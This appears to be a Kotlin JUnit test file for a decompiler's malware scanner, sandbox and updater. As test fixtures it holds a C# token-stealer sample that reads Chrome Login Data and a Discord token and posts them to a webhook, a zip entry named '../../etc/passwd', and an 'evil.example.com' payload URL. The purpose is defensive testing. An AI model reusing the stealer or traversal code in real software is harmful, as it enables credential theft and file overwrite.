package com.example.desktop

import android.content.Context
import com.example.core.engine.BackendType
import com.example.core.security.AndroidAssetThreatModuleSource
import com.example.core.security.ContextualDataFlowAnalyzer
import com.example.core.security.ScanSensitivity
import com.example.core.security.ThreatDatabaseRepository
import com.example.core.security.ThreatDisposition
import com.example.desktop.ui.ByteLabDesktopAccent
import com.example.desktop.ui.DesktopCodeEditorSettings
import com.example.desktop.ui.DesktopPreferences
import com.example.desktop.ui.DesktopUiMode
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class DesktopUpgradeParityTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    @Test
    fun threatDatabaseStreamsAll11ModulesAndDetailsOnDesktop() {
        val ctx = Context(tempFolder.newFolder("threat_db_ctx"))
        val repo = ThreatDatabaseRepository(AndroidAssetThreatModuleSource(ctx))
        val summaries = repo.ensureIndexed()
        val modules = repo.getModuleStats()

        assertTrue("Expected 11 modular threat DB files on Desktop, got ${modules.size}", modules.size >= 11)
        assertTrue("Expected indexed threat summaries", summaries.isNotEmpty())

        val detail = repo.loadEntryDetail(summaries.first())
        assertNotNull("Expected lazy rule detail to stream cleanly", detail)
        assertTrue(detail!!.description.isNotBlank())
    }

    @Test
    fun contextualScannerDistinguishesCrashReportFromCredentialExfil() {
        val ctx = Context(tempFolder.newFolder("scanner_ctx"))
        val repo = ThreatDatabaseRepository(AndroidAssetThreatModuleSource(ctx))
        repo.ensureIndexed()

        val benignLogs = """
            public class CrashReporter {
                public void SendCrash(Exception ex) {
                    string payload = "App version 1.0 stacktrace: " + ex.Message;
                    httpClient.PostAsync("https://discord.com/api/webhooks/123/abc", new StringContent(payload));
                }
            }
        """.trimIndent()
        val benignFindings = ContextualDataFlowAnalyzer.analyzeFileContent(
            filePath = "CrashReporter.cs",
            content = benignLogs,
            threatDb = repo,
            sensitivity = ScanSensitivity.BALANCED
        )
        assertTrue(
            "Benign crash log webhook should not be CONFIRMED_MALICIOUS",
            benignFindings.none { it.disposition == ThreatDisposition.CONFIRMED_MALICIOUS }
        )

        val stealerCode = """
            public class TokenStealer {
                public void Run() {
                    string chromeDb = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\Google\\Chrome\\User Data\\Default\\Login Data";
                    string cookies = File.ReadAllText(chromeDb);
                    string token = Environment.GetEnvironmentVariable("DISCORD_TOKEN");
                    httpClient.PostAsync("https://discord.com/api/webhooks/999/xyz", new StringContent(cookies + token));
                }
            }
        """.trimIndent()
        val maliciousFindings = ContextualDataFlowAnalyzer.analyzeFileContent(
            filePath = "TokenStealer.cs",
            content = stealerCode,
            threatDb = repo,
            sensitivity = ScanSensitivity.BALANCED
        )
        assertTrue(
            "Credential stealer transmitting tokens/Login Data to webhook must trigger CONFIRMED_MALICIOUS",
            maliciousFindings.any { it.disposition == ThreatDisposition.CONFIRMED_MALICIOUS }
        )
    }

    @Test
    fun desktopSandboxBlocksPathTraversalAndGatesDryTraceBehindConsent(): Unit = runBlocking {
        val appDir = tempFolder.newFolder("sandbox_dir")
        val manager = DesktopSandboxManager(appDir)

        val maliciousZip = File(appDir, "traversal.apk")
        ZipOutputStream(maliciousZip.outputStream()).use { zos ->
            zos.putNextEntry(ZipEntry("../../etc/passwd"))
            zos.write("root:x:0:0".toByteArray())
            zos.closeEntry()
        }

        val insp = manager.inspectFileBounded(maliciousZip)
        assertTrue("Expected traversal entry recorded", insp.pathTraversalAttempts.isNotEmpty())
        assertTrue("Expected blocked operation recorded", insp.blockedOperations.isNotEmpty())

        // Without authorization dry-trace must fail
        val sampleFile = File(appDir, "sample.txt").apply {
            writeText("ProcessBuilder(\"whoami\").start()")
        }
        val denied = manager.runDisposableTraceIfAuthorized(sampleFile)
        assertTrue("Dry-trace must be rejected before user authorization", denied.isFailure)

        // Authorize & verify dry-trace runs with network policy enforcement
        manager.updateConfig(manager.config.value.copy(dynamicAnalysisAuthorized = true))
        val allowed = manager.runDisposableTraceIfAuthorized(sampleFile)
        assertTrue("Dry-trace should succeed once authorized", allowed.isSuccess)
        assertTrue(allowed.getOrThrow().networkBlocked)
    }

    @Test
    fun desktopGitHubUpdaterSemVerAndWindowsAssetPriority() {
        assertTrue(DesktopGitHubUpdater.compareSemVer("0.0.2", "0.0.1") > 0)
        assertTrue(DesktopGitHubUpdater.compareSemVer("0.1.0", "0.0.9") > 0)
        assertEquals(0, DesktopGitHubUpdater.compareSemVer("v0.0.1", "0.0.1"))

        assertTrue(DesktopGitHubUpdater.isTrustedHttpsUrl("https://github.com/LoafyHehe/ByteLab-Decompiler/releases"))
        assertFalse(DesktopGitHubUpdater.isTrustedHttpsUrl("http://github.com/LoafyHehe/ByteLab-Decompiler"))
        assertFalse(DesktopGitHubUpdater.isTrustedHttpsUrl("https://evil.example.com/payload.exe"))

        val releaseJson = """
            {
              "tag_name": "v0.0.2",
              "name": "ByteLab v0.0.2",
              "body": "SHA256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
              "html_url": "https://github.com/LoafyHehe/ByteLab-Decompiler/releases/tag/v0.0.2",
              "prerelease": false,
              "assets": [
                {
                  "name": "ByteLab-v0.0.2-android-release.apk",
                  "browser_download_url": "https://github.com/LoafyHehe/ByteLab-Decompiler/releases/download/v0.0.2/ByteLab-v0.0.2-android-release.apk",
                  "size": 123456
                },
                {
                  "name": "ByteLab-v0.0.2-windows-setup.exe",
                  "browser_download_url": "https://github.com/LoafyHehe/ByteLab-Decompiler/releases/download/v0.0.2/ByteLab-v0.0.2-windows-setup.exe",
                  "size": 987654
                }
              ]
            }
        """.trimIndent()
        val parsed = DesktopGitHubUpdater.parseReleaseJson(releaseJson)
        assertNotNull(parsed)
        assertEquals("0.0.2", parsed!!.normalizedVersion)
        assertEquals("ByteLab-v0.0.2-windows-setup.exe", parsed.apkAsset?.name)
        assertEquals("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef", parsed.expectedSha256)
    }

    @Test
    fun desktopPreferencesDefaultToExperimentalAndCrimsonRedAndRoundTrip() {
        val defaults = DesktopPreferences()
        assertEquals(DesktopUiMode.EXPERIMENTAL, defaults.uiMode)
        assertEquals(ByteLabDesktopAccent.CRIMSON_RED, defaults.accentColor)
        assertTrue(defaults.autoMalwareScan)

        val customized = defaults.copy(
            uiMode = DesktopUiMode.CLASSIC,
            accentColor = ByteLabDesktopAccent.VIOLET_PULSE,
            preferredDecompiler = BackendType.KOTLIN,
            editorSettings = DesktopCodeEditorSettings(
                syntaxHighlighting = false,
                showLineNumbers = false,
                fontSizeSp = 15,
                wordWrap = true,
                tabSize = 2
            )
        )
        val json = Json { encodeDefaults = true; ignoreUnknownKeys = true }
        val decoded = json.decodeFromString<DesktopPreferences>(json.encodeToString(customized))
        assertEquals(customized, decoded)
    }
}
